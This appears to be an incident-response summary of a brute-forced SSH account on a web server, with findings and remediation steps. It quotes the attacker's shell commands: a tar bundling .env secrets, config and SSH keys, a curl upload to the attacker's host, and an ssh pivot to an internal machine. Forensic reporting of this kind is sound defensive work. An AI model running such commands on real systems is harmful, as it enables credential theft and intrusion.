## Investigation Summary: web01 Compromise

**YES — data was taken.** The server was compromised via successful brute-force attack, and sensitive data was exfiltrated to the attacker's server.

---

### **CONFIRMED Findings**

#### 1. **Brute-Force Attack on deploy Account** 
**Confidence: CONFIRMED** (independently verified)

- **Attacker IP:** 198.51.100.147
- **Target:** deploy user (password-based login)
- **Timeline:** Apr 13, 02:00–02:13:22
- **Attempts:** 46 failed password attempts
- **Why confident:** Auth log directly shows failed login attempts from single IP against single user; pattern is unambiguous.

#### 2. **Brute-Force Attack Succeeded**
**Confidence: CONFIRMED** (independently verified)

- **Compromise time:** Apr 13, 02:13:22
- **Method:** Password authentication (not public key)
- **Account compromised:** deploy
- **Why confident:** Auth log line 271 shows successful password login from the same attacker IP immediately after brute-force attempts ended. This is the hallmark of a successful compromise.

#### 3. **Data Exfiltration: Sensitive Files Stolen**
**Confidence: CONFIRMED** (evidence-cited)

- **Files stolen:**
  - `/var/www/shop/.env` — Application environment variables (likely database credentials, API keys, secrets)
  - `/var/www/shop/config` — Application configuration directory
  - `/home/deploy/.ssh` — SSH private keys for lateral movement
  
- **Evidence:** Shell history shows command `tar czf /tmp/.c.tgz /var/www/shop/.env /var/www/shop/config /home/deploy/.ssh` (line 19)
- **Why confident:** Direct command in attacker's shell history proving intent to steal specific sensitive paths.

#### 4. **Data Uploaded to Attacker's Server**
**Confidence: CONFIRMED** (evidence-cited)

- **Destination:** 198.51.100.147:8000 (attacker's IP)
- **Method:** HTTP PUT via curl
- **Command:** `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u`
- **Evidence:** Shell history line 20
- **Why confident:** Direct curl command with upload flag (-T) to attacker-controlled destination.

#### 5. **Lateral Movement Attempt**
**Confidence: CONFIRMED** (evidence-cited)

- **Target:** 10.20.0.31 (internal host)
- **Method:** SSH using stolen private key (`~/.ssh/id_ed25519`)
- **User:** deploy
- **Command:** `ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'`
- **Evidence:** Shell history line 23
- **Why confident:** Attacker attempted to pivot to another host using the stolen key; `-o StrictHostKeyChecking=no` indicates automation/scripting.

---

### **What Was NOT Found**

- **No persistence mechanisms** (cron, systemd units, backdoor accounts, SSH key injection) — attacker focused on quick exfiltration, not long-term access.
- **No rootkit or kernel module compromise** — standard brute-force and exfiltration only.

---

### **Threat Classification**

This is a **confirmed data breach**. The attacker:
1. Brute-forced weak SSH credentials on the deploy account
2. Exfiltrated application secrets (.env), configuration, and SSH keys
3. Likely gained access to the application database and other internal systems via the stolen credentials
4. Attempted lateral movement to other internal hosts

**Immediate actions required:** Rotate all credentials in stolen .env files, audit internal hosts reachable from 10.20.0.31, check if the other host (10.20.0.31) was successfully compromised.